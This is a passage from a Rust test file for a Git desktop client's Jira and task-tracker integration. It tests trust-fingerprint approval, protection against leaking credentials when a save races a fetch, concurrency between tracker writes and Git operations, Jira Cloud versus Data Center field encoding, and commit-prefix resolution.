                    { "key": "apiToken", "label": "Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    // 3. Clicking Approve with the previously reviewed fingerprint MUST be rejected
    let stale_err = approve_task_tracker_trust(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &ApproveTaskTrackerTrustRequest {
            project_id: "proj-stale-approve".to_string(),
            expected: reviewed_fingerprint.clone(),
        },
    )
    .await
    .expect_err("stale fingerprint approval must be rejected");
    assert_eq!(stale_err.stage, "tracker.trust.stale");
    assert!(load_repo_state(wf_ctx.handle.git_dir())
        .unwrap()
        .task_tracker_trust
        .is_none());

    // 4. An ordinary Settings save (saving the first credential) MUST NOT auto-approve trust:
    //    it saves the secret and returns `trust_requires_approval: true, trust_approved: false`
    //    with the updated fingerprint and origins for explicit review.
    let saved = save_task_tracker_settings_with_app_dir(
        &wf_ctx,
        &SaveTaskTrackerSettingsRequest {
            project_id: "proj-stale-approve".to_string(),
            values: BTreeMap::new(),
            secret_updates: BTreeMap::from([(
                "apiToken".to_string(),
                Some("new-secret".to_string()),
            )]),
            proxy: None,
            proxy_password: None,
        },
        secrets.clone(),
        Some(config_paths.app_dir()),
    )
    .await
    .expect("ordinary tracker settings save should succeed without auto-approving trust");
    assert!(saved.trust_requires_approval);
    assert!(!saved.trust_approved);
    assert!(load_repo_state(wf_ctx.handle.git_dir())
        .unwrap()
        .task_tracker_trust
        .is_none());

    // 5. After reloading Settings to review the new fingerprint, explicit approval succeeds
    let approved = approve_current_trust(&wf_ctx, &config_paths, secrets)
        .await
        .expect("freshly reviewed fingerprint approval should succeed");
    assert!(approved.trust_approved);
}

#[tokio::test]
async fn first_time_credential_save_overlapping_runtime_prep_never_leaks_unverified_secret() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    /// SecretStore that simulates a concurrent first-time Settings save injecting a secret
    /// immediately after the first `get_secret` read. If runtime preparation reads `SecretStore`
    /// twice (once in `verify_trust` and again when building `ProviderExecutionContext`), the
    /// second read would inject the unverified secret into an invocation that passed verification
    /// with `has_secrets == false`.
    struct OverlappingFirstSaveSecretStore {
        inner: InMemorySecretStore,
        target_account: String,
        injected_secret: String,
        read_count: AtomicUsize,
    }

    impl SecretStore for OverlappingFirstSaveSecretStore {
        fn set_secret(
            &self,
            service: &str,
            account: &str,
            secret: &str,
        ) -> Result<(), crate::error::AppError> {
            self.inner.set_secret(service, account, secret)
        }

        fn get_secret(
            &self,
            service: &str,
            account: &str,
        ) -> Result<Option<String>, crate::error::AppError> {
            let val = self.inner.get_secret(service, account)?;
            if account == self.target_account {
                let prev = self.read_count.fetch_add(1, Ordering::SeqCst);
                if prev == 0 {
                    // Simulate a concurrent first-time Settings save landing right after read #1.
                    self.inner
                        .set_secret(service, account, &self.injected_secret)?;
                }
            }
            Ok(val)
        }

        fn delete_secret(
            &self,
            service: &str,
            account: &str,
        ) -> Result<bool, crate::error::AppError> {
            self.inner.delete_secret(service, account)
        }
    }

    let (base_url, recorded) = start_mock_http_server(|_req| {
        MockHttpResponse::json(
            200,
            &json!({
                "startAt": 0,
                "maxResults": 50,
                "total": 1,
                "issues": [
                    {
                        "key": "TOC-1",
                        "fields": {
                            "summary": "No secret leak",
                            "status": { "name": "To Do", "statusCategory": { "key": "new" } }
                        }
                    }
                ]
            }),
        )
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) = setup_test_repo("proj-toctou").await;
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": base_url, "apiVersion": "2" },
                "userSettings": [
                    { "key": "apiToken", "label": "API Token", "secret": true }
                ]
            }
        })
        .to_string(),
    )
    .unwrap();

    let token_account =
        SecretManager::<OsKeyringStore>::tracker_secret_account("proj-toctou", "apiToken");
    let overlapping_store = Arc::new(OverlappingFirstSaveSecretStore {
        inner: InMemorySecretStore::new(),
        target_account: token_account,
        injected_secret: "FIRST_CONCURRENT_SECRET_XYZ".to_string(),
        read_count: AtomicUsize::new(0),
    });

    // Run #1: snapshot sees no secret yet, concurrent save injects `FIRST_CONCURRENT_SECRET_XYZ`
    // right after read #1. Runtime MUST build `ProviderExecutionContext` from the same empty
    // snapshot (only 1 read!) and NEVER send the newly saved secret without approval.
    let first_res = fetch_tracker_tasks(&wf_ctx, &config_paths, overlapping_store.clone())
        .await
        .expect("unauthenticated bundled fetch using empty snapshot should succeed");
    assert_eq!(first_res.tasks.len(), 1);
    assert_eq!(
        overlapping_store.read_count.load(Ordering::SeqCst),
        1,
        "prepare_tracker_runtime must read each keyring secret exactly once (no TOCTOU re-read)"
    );
    {
        let reqs = recorded.lock().unwrap();
        assert_eq!(reqs.len(), 1);
        assert!(
            !reqs[0].headers.contains_key("authorization"),
            "newly saved unapproved secret must NEVER be attached to the overlapping request: {:?}",
            reqs[0].headers
        );
    }

    // Run #2: now the single snapshot reads `FIRST_CONCURRENT_SECRET_XYZ`, so `verify_trust`
    // sees `has_secrets == true` and MUST reject before making any outbound HTTP request.
    let second_err = fetch_tracker_tasks(&wf_ctx, &config_paths, overlapping_store.clone())
        .await
        .expect_err("subsequent fetch seeing saved secret must require explicit approval");
    assert_eq!(second_err.stage, "tracker.trust.approval_required");
    assert_eq!(
        recorded.lock().unwrap().len(),
        1,
        "blocked credentialed fetch must not perform any outbound HTTP request"
    );
}

#[tokio::test]
async fn trust_invalidation_preserves_concurrent_repo_state_updates_and_never_clobbers_newer_approval()
{
    use crate::config::TrackerTrustApproval;
    use crate::tracker::trust::invalidate_stale_trust_if_unchanged;

    let (_repo_dir, _app_base, _config_paths, _pm, wf_ctx) =
        setup_test_repo("proj-state-cas").await;

    let old_approval = TrackerTrustApproval {
        provider_type: "jira".to_string(),
        script_source: "BUNDLED".to_string(),
        script_sha256: "aaaa".to_string(),
        destination_origin: Some("https://old.example".to_string()),
        allowed_origins: Vec::new(),
    };
    let newer_approval = TrackerTrustApproval {
        provider_type: "jira".to_string(),
        script_source: "BUNDLED".to_string(),
        script_sha256: "bbbb".to_string(),
        destination_origin: Some("https://new.example".to_string()),
        allowed_origins: Vec::new(),
    };

    // Simulate concurrent favorite + settings updates that happened after old_approval was read
    let state = RepoLocalState {
        favorite_branches: vec!["refs/heads/main".to_string(), "refs/heads/dev".to_string()],
        task_tracker_settings: BTreeMap::from([(
            "email".to_string(),
            "updated@studio.dev".to_string(),
        )]),
        task_tracker_trust: Some(old_approval.clone()),
        ..Default::default()
    };
    save_repo_state(wf_ctx.handle.git_dir(), &state).unwrap();

    // Conditional invalidation clears ONLY `old_approval`, preserving favorites & settings
    invalidate_stale_trust_if_unchanged(&wf_ctx.handle, &old_approval)
        .await
        .expect("conditional invalidation should succeed");

    let after_first = load_repo_state(wf_ctx.handle.git_dir()).unwrap();
    assert!(after_first.task_tracker_trust.is_none());
    assert_eq!(
        after_first.favorite_branches,
        vec!["refs/heads/main".to_string(), "refs/heads/dev".to_string()]
    );
    assert_eq!(
        after_first.task_tracker_settings.get("email").map(String::as_str),
        Some("updated@studio.dev")
    );

    // If a concurrent Settings save already wrote `newer_approval`, invalidating `old_approval`
    // MUST NOT clobber `newer_approval`.
    let mut with_newer = after_first;
    with_newer.task_tracker_trust = Some(newer_approval.clone());
    save_repo_state(wf_ctx.handle.git_dir(), &with_newer).unwrap();

    invalidate_stale_trust_if_unchanged(&wf_ctx.handle, &old_approval)
        .await
        .expect("conditional invalidation when newer approval exists should succeed");

    let after_second = load_repo_state(wf_ctx.handle.git_dir()).unwrap();
    assert_eq!(after_second.task_tracker_trust, Some(newer_approval));
}

// ---------------------------------------------------------------------------
// 12. Tracker Writes Decoupled From Git Read Cancellation
// ---------------------------------------------------------------------------

#[tokio::test]
async fn tracker_writes_survive_concurrent_git_mutation_without_false_cancellation() {
    let applied_count = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let server_applied = Arc::new(Notify::new());
    let release_response = Arc::new(Notify::new());

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let base_url = format!("http://127.0.0.1:{}", addr.port());

    let applied_srv = Arc::clone(&applied_count);
    let server_applied_srv = Arc::clone(&server_applied);
    let release_srv = Arc::clone(&release_response);
    tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = vec![0u8; 4096];
            let _ = stream.read(&mut buf).await;
            // Server applies the comment immediately, THEN pauses before returning HTTP 201
            applied_srv.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            server_applied_srv.notify_one();
            release_srv.notified().await;

            let body = json!({ "id": "cmt-999" }).to_string();
            let raw = format!(
                "HTTP/1.1 201 Created\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(raw.as_bytes()).await;
            let _ = stream.shutdown().await;
        }
    });

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) =
        setup_test_repo("proj-write-safe").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": base_url, "apiVersion": "2" },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let wf_for_write = wf_ctx.clone();
    let paths_for_write = config_paths.clone();
    let secrets_for_write = secrets.clone();
    let write_task = tokio::spawn(async move {
        add_tracker_comment(
            &wf_for_write,
            &paths_for_write,
            secrets_for_write,
            &AddTaskCommentRequest {
                project_id: "proj-write-safe".to_string(),
                task_key: "GAME-77".to_string(),
                text: "Ship it once!".to_string(),
            },
        )
        .await
    });

    // Wait until the remote tracker server has applied the write
    server_applied.notified().await;
    assert_eq!(applied_count.load(std::sync::atomic::Ordering::SeqCst), 1);

    // Run a concurrent Git mutation on the SAME project actor (fires cancel_all_background()).
    // It must acquire the lane immediately (not blocked by the tracker write) AND must NOT
    // cancel the in-flight tracker write!
    let mut_start = Instant::now();
    wf_ctx
        .handle
        .run_mutation(
            MutationOperation::Commit,
            MutationContentionPolicy::Reject,
            || async { Ok(()) },
        )
        .await
        .expect("Git mutation must acquire lane without waiting on remote tracker write");
    assert!(
        mut_start.elapsed() < Duration::from_secs(2),
        "Git mutation must not be stalled by tracker write"
    );

    // Release the server's HTTP 201 response after the Git mutation has already finished
    release_response.notify_one();

    let comment_res = write_task
        .await
        .unwrap()
        .expect("tracker write must NOT return false Cancelled error after server applied it");
    assert_eq!(comment_res.task_key, "GAME-77");
    assert_eq!(comment_res.comment_id.as_deref(), Some("cmt-999"));
    assert_eq!(applied_count.load(std::sync::atomic::Ordering::SeqCst), 1);
}

// ---------------------------------------------------------------------------
// 13. Jira Cloud ADF vs Data Center Plain String for Multiline Transition Fields
// ---------------------------------------------------------------------------

#[tokio::test]
async fn jira_cloud_and_datacenter_encode_multiline_transition_fields_correctly() {
    let posted_cloud_body: Arc<Mutex<Option<Value>>> = Arc::new(Mutex::new(None));
    let posted_cloud_srv = Arc::clone(&posted_cloud_body);

    let (cloud_url, _cloud_reqs) = start_mock_http_server(move |req| {
        if req.method == "GET" && req.target.contains("/rest/api/3/issue/CLD-9/transitions") {
            return MockHttpResponse::json(
                200,
                &json!({
                    "transitions": [
                        {
                            "id": "51",
                            "name": "Submit QA",
                            "to": { "name": "Testing", "statusCategory": { "key": "indeterminate" } },
                            "fields": {
                                "description": {
                                    "required": true,
                                    "name": "Description",
                                    "schema": { "type": "string", "system": "description" }
                                },
                                "environment": {
                                    "required": true,
                                    "name": "Environment",
                                    "schema": { "type": "string", "system": "environment" }
                                },
                                "customfield_10050": {
                                    "required": true,
                                    "name": "Release Notes",
                                    "schema": {
                                        "type": "string",
                                        "custom": "com.atlassian.jira.plugin.system.customfieldtypes:textarea"
                                    }
                                }
                            }
                        }
                    ]
                }),
            );
        }
        if req.method == "POST" && req.target == "/rest/api/3/issue/CLD-9/transitions" {
            let parsed: Value = serde_json::from_str(&req.body).unwrap();
            *posted_cloud_srv.lock().unwrap() = Some(parsed);
            return MockHttpResponse::no_content();
        }
        MockHttpResponse::json(404, &json!({ "errorMessages": ["Not found"] }))
    })
    .await;

    let posted_dc_body: Arc<Mutex<Option<Value>>> = Arc::new(Mutex::new(None));
    let posted_dc_srv = Arc::clone(&posted_dc_body);

    let (dc_url, _dc_reqs) = start_mock_http_server(move |req| {
        if req.method == "GET" && req.target.contains("/rest/api/2/issue/DC-9/transitions") {
            return MockHttpResponse::json(
                200,
                &json!({
                    "transitions": [
                        {
                            "id": "51",
                            "name": "Submit QA",
                            "to": { "name": "Testing", "statusCategory": { "key": "indeterminate" } },
                            "fields": {
                                "description": {
                                    "required": true,
                                    "name": "Description",
                                    "schema": { "type": "string", "system": "description" }
                                },
                                "environment": {
                                    "required": true,
                                    "name": "Environment",
                                    "schema": { "type": "string", "system": "environment" }
                                },
                                "customfield_10050": {
                                    "required": true,
                                    "name": "Release Notes",
                                    "schema": {
                                        "type": "string",
                                        "custom": "com.atlassian.jira.plugin.system.customfieldtypes:textarea"
                                    }
                                }
                            }
                        }
                    ]
                }),
            );
        }
        if req.method == "POST" && req.target == "/rest/api/2/issue/DC-9/transitions" {
            let parsed: Value = serde_json::from_str(&req.body).unwrap();
            *posted_dc_srv.lock().unwrap() = Some(parsed);
            return MockHttpResponse::no_content();
        }
        MockHttpResponse::json(404, &json!({ "errorMessages": ["Not found"] }))
    })
    .await;

    let (repo_dir, _app_base, config_paths, _pm, wf_ctx) =
        setup_test_repo("proj-adf-transitions").await;
    let secrets = Arc::new(InMemorySecretStore::new());

    // --- Cloud v3 ---
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": cloud_url, "deploymentType": "cloud" },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let cloud_trs = get_tracker_transitions(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &GetTaskTransitionsRequest {
            project_id: "proj-adf-transitions".to_string(),
            task_key: "CLD-9".to_string(),
        },
    )
    .await
    .expect("cloud getTransitions should succeed");
    assert_eq!(cloud_trs.transitions[0].fields.len(), 3);
    for field in &cloud_trs.transitions[0].fields {
        assert_eq!(
            field.field_type,
            TransitionFieldType::Textarea,
            "field '{}' should map to Textarea",
            field.id
        );
    }

    let mut fields = BTreeMap::new();
    fields.insert(
        "description".to_string(),
        TransitionFieldValue::Text("First line\nSecond line".to_string()),
    );
    fields.insert(
        "environment".to_string(),
        TransitionFieldValue::Text("Windows 11".to_string()),
    );
    fields.insert(
        "customfield_10050".to_string(),
        TransitionFieldValue::Text("Fixed shader crash\n\nVerified in QA".to_string()),
    );

    let cloud_res = transition_tracker_task(
        &wf_ctx,
        &config_paths,
        secrets.clone(),
        &TransitionTaskRequest {
            project_id: "proj-adf-transitions".to_string(),
            task_key: "CLD-9".to_string(),
            transition_id: "51".to_string(),
            fields: fields.clone(),
        },
    )
    .await
    .expect("cloud transition should succeed");
    assert!(cloud_res.success);

    let cloud_payload = posted_cloud_body
        .lock()
        .unwrap()
        .clone()
        .expect("cloud POST body should be recorded");
    assert_eq!(
        cloud_payload["fields"]["description"],
        json!({
            "type": "doc",
            "version": 1,
            "content": [
                { "type": "paragraph", "content": [{ "type": "text", "text": "First line" }] },
                { "type": "paragraph", "content": [{ "type": "text", "text": "Second line" }] }
            ]
        })
    );
    assert_eq!(
        cloud_payload["fields"]["environment"],
        json!({
            "type": "doc",
            "version": 1,
            "content": [
                { "type": "paragraph", "content": [{ "type": "text", "text": "Windows 11" }] }
            ]
        })
    );
    assert_eq!(
        cloud_payload["fields"]["customfield_10050"],
        json!({
            "type": "doc",
            "version": 1,
            "content": [
                { "type": "paragraph", "content": [{ "type": "text", "text": "Fixed shader crash" }] },
                { "type": "paragraph", "content": [] },
                { "type": "paragraph", "content": [{ "type": "text", "text": "Verified in QA" }] }
            ]
        })
    );

    // --- Data Center v2 ---
    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "jira",
                "config": { "baseUrl": dc_url, "deploymentType": "datacenter" },
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();

    let dc_res = transition_tracker_task(
        &wf_ctx,
        &config_paths,
        secrets,
        &TransitionTaskRequest {
            project_id: "proj-adf-transitions".to_string(),
            task_key: "DC-9".to_string(),
            transition_id: "51".to_string(),
            fields,
        },
    )
    .await
    .expect("Data Center transition should succeed");
    assert!(dc_res.success);

    let dc_payload = posted_dc_body
        .lock()
        .unwrap()
        .clone()
        .expect("Data Center POST body should be recorded");
    assert_eq!(
        dc_payload["fields"]["description"],
        json!("First line\nSecond line")
    );
    assert_eq!(dc_payload["fields"]["environment"], json!("Windows 11"));
    assert_eq!(
        dc_payload["fields"]["customfield_10050"],
        json!("Fixed shader crash\n\nVerified in QA")
    );
}

// ---------------------------------------------------------------------------
// 14. Command-Path Commit Prefix Consistency & Inside-Mutation Branch Revalidation
// ---------------------------------------------------------------------------

#[tokio::test]
async fn command_path_commit_prefix_resolves_authoritative_branch_inside_mutation_lane() {
    use crate::commands::{
        approve_task_tracker_trust_with_services, commit_only_with_services,
        fetch_tracker_tasks_with_services, list_local_changes_with_services,
    };
    use crate::config::{save_projects_registry, ProjectEntry, ProjectsRegistry};
    use crate::ue_plugin::UePluginServiceConfig;
    use crate::DesktopServices;

    let repo_dir = TempDir::new().unwrap();
    let app_base = TempDir::new().unwrap();
    let config_paths = ConfigPaths::from_base_dir(app_base.path());
    fs::create_dir_all(config_paths.app_dir()).unwrap();

    let git = GitRunner::resolve_default(None).await.unwrap();
    git.run(
        GitCommand::new("init")
            .cwd(repo_dir.path())
            .args(["-b", "feature/PROJ-1"])
            .stage("test.init"),
    )
    .await
    .unwrap();
    git.run(
        GitCommand::new("config")
            .cwd(repo_dir.path())
            .args(["user.name", "Allex"])
            .stage("test.cfg"),
    )
    .await
    .unwrap();
    git.run(
        GitCommand::new("config")
            .cwd(repo_dir.path())
            .args(["user.email", "allex@studio.test"])
            .stage("test.cfg"),
    )
    .await
    .unwrap();

    // Repo-local provider returning distinct prefixes based on matched task metadata (`taskType`)
    let script_path = repo_provider_path(repo_dir.path(), "cmdprefix");
    fs::create_dir_all(script_path.parent().unwrap()).unwrap();
    fs::write(
        &script_path,
        r#"
        module.exports = {
          fetchTasks() {
            return [
              {
                key: "PROJ-1",
                title: "Fix crash",
                taskType: "Bug",
                branchHint: "feature/PROJ-1",
                statusLabel: "In Progress",
                statusCategory: "in_progress"
              },
              {
                key: "PROJ-2",
                title: "Add shader",
                taskType: "Feature",
                branchHint: "feature/PROJ-2",
                statusLabel: "In Progress",
                statusCategory: "in_progress"
              }
            ];
          },
          getTaskUrlForBranch() { return null; },
          getCommitPrefix(branchName, task) {
            if (task && task.taskType && task.key) {
              return "[" + task.taskType.toUpperCase() + ":" + task.key + "] ";
            }
            return "[FALLBACK:" + branchName + "] ";
          }
        };
        "#,
    )
    .unwrap();

    fs::write(
        repo_dir.path().join("gitquay.json"),
        json!({
            "version": 1,
            "taskTracker": {
                "type": "cmdprefix",
                "config": {},
                "userSettings": []
            }
        })
        .to_string(),
    )
    .unwrap();
    fs::write(repo_dir.path().join("README.md"), "base\n").unwrap();
    git.run(
        GitCommand::new("add")
            .cwd(repo_dir.path())
            .args(["-A"])
            .stage("test.add"),
    )
    .await
    .unwrap();
    git.run(
        GitCommand::new("commit")
            .cwd(repo_dir.path())
            .args(["-m", "Initial commit"])
            .stage("test.commit"),
    )
    .await
    .unwrap();

    // Create second branch `feature/PROJ-2` at same commit, stay on `feature/PROJ-1`
    git.run(
        GitCommand::new("branch")
            .cwd(repo_dir.path())
            .args(["feature/PROJ-2"])
            .stage("test.branch"),
    )
    .await
    .unwrap();

    // Register project in projects.json and start DesktopServices with InMemorySecretStore
    let mut registry = ProjectsRegistry::default();
    registry.projects.push(ProjectEntry {
        id: "proj-cmd".to_string(),
        name: "CmdProj".to_string(),
        path: repo_dir.path().display().to_string(),
        project_file: None,
        adapter_id: "generic".to_string(),
        engine_path_override: None,
        custom_overrides: Default::default(),
    });
    save_projects_registry(config_paths.app_dir(), &registry).unwrap();

    let plugin_cfg = UePluginServiceConfig::ephemeral(false);

    let secrets = Arc::new(InMemorySecretStore::new());
    let services = Arc::new(
        DesktopServices::start_with_config(config_paths.clone(), plugin_cfg)
            .await
            .expect("DesktopServices should start")
            .with_secret_store(secrets.clone()),
    );

    // Approve repo-local provider via the command helper
    let wf_ctx = services.resolve_workflow_context("proj-cmd").await.unwrap();
    let settings_snap = get_task_tracker_settings_with_app_dir(
        &wf_ctx,
        secrets.clone(),
        Some(config_paths.app_dir()),
    )
    .await
    .unwrap();
    approve_task_tracker_trust_with_services(
        &ApproveTaskTrackerTrustRequest {
            project_id: "proj-cmd".to_string(),
            expected: TrackerTrustFingerprint {
                provider_type: settings_snap.provider.provider_type.unwrap(),
                script_source: settings_snap.resolved_script_source.unwrap(),
                script_sha256: settings_snap.resolved_script_sha256.unwrap(),
                allowed_origins: settings_snap.resolved_allowed_origins,
            },
        },
        &services,
    )
    .await
    .expect("command-path trust approval should succeed");

    // Fetch tasks via command helper (populates DesktopServices::cached_tasks)
    let fetched = fetch_tracker_tasks_with_services("proj-cmd", &services)
        .await
        .expect("fetch_tracker_tasks_with_services should succeed");
    assert_eq!(fetched.tasks.len(), 2);

    // Preview on `feature/PROJ-1` uses matched Bug task metadata
    fs::write(repo_dir.path().join("README.md"), "change-on-proj-1\n").unwrap();
    let preview_1 = list_local_changes_with_services("proj-cmd", &services)
        .await
        .expect("preview on feature/PROJ-1 should succeed");
    assert_eq!(
        preview_1.suggested_commit_prefix.as_deref(),
        Some("[BUG:PROJ-1] ")
    );

    // Hold a concurrent SwitchBranch mutation switching to `feature/PROJ-2`; verify that
    // commit_only_with_services rejects while the switch is active instead of resolving a stale
    // pre-switch prefix outside the mutation lane.
    let switch_entered = Arc::new(Notify::new());
    let finish_switch = Arc::new(Notify::new());
    let switch_entered_m = Arc::clone(&switch_entered);
    let finish_switch_m = Arc::clone(&finish_switch);
    let handle_for_switch = wf_ctx.handle.clone();
    let repo_for_switch = repo_dir.path().to_path_buf();
    let git_for_switch = git.clone();

    let switch_task = tokio::spawn(async move {
        handle_for_switch
            .run_mutation(
                MutationOperation::SwitchBranch,
                MutationContentionPolicy::Reject,
                move || async move {
                    switch_entered_m.notify_one();
                    finish_switch_m.notified().await;
                    git_for_switch
                        .run(
                            GitCommand::new("checkout")
                                .cwd(&repo_for_switch)
                                .args(["feature/PROJ-2"])
                                .stage("test.checkout"),
                        )
                        .await?;
                    Ok(())
                },
            )
            .await
    });

    switch_entered.notified().await;

    // While SwitchBranch holds the lane, commit_only_with_services must immediately fail busy
    let busy_err = commit_only_with_services(
        CommitRequest {
            project_id: "proj-cmd".to_string(),
            message: "Should not run during switch".to_string(),
            paths: Some(vec!["README.md".to_string()]),
            auto_prefix: Some(true),
            task_key: None,
            commit_prefix: None,
            auto_unlock_lfs: Some(false),
        },
        &services,
    )
    .await
    .expect_err("commit_only_with_services must not run concurrently with SwitchBranch");
    assert!(
        busy_err.stage.contains("busy") || busy_err.message.to_lowercase().contains("busy"),
        "expected mutation busy error, got: {busy_err:?}"
    );

    // Let the switch to `feature/PROJ-2` complete, then commit via the command path
    finish_switch.notify_one();
    switch_task.await.unwrap().expect("branch switch should succeed");

    let preview_2 = list_local_changes_with_services("proj-cmd", &services)
        .await
        .expect("preview on feature/PROJ-2 should succeed");
    assert_eq!(
        preview_2.suggested_commit_prefix.as_deref(),
        Some("[FEATURE:PROJ-2] ")
    );

    let commit_res = commit_only_with_services(
        CommitRequest {
            project_id: "proj-cmd".to_string(),
            message: "Implement shader pass".to_string(),
            paths: Some(vec!["README.md".to_string()]),
            auto_prefix: Some(true),
            task_key: None,
            commit_prefix: None,
            auto_unlock_lfs: Some(false),
        },
        &services,
    )
    .await
    .expect("commit_only_with_services should succeed on feature/PROJ-2");

    assert_eq!(commit_res.branch.as_deref(), Some("feature/PROJ-2"));
    assert_eq!(
        commit_res.applied_prefix.as_deref(),
        Some("[FEATURE:PROJ-2] ")
    );
    assert_eq!(
        commit_res.message,
        "[FEATURE:PROJ-2] Implement shader pass"
    );
    let git_msg = git
        .run(
            GitCommand::new("log")
                .cwd(repo_dir.path())
                .args(["-1", "--pretty=%s"])
                .stage("test.log"),
        )
        .await
        .unwrap();
    assert_eq!(
        git_msg.stdout_str().trim(),
        "[FEATURE:PROJ-2] Implement shader pass"
    );

    services.shutdown().await;
}
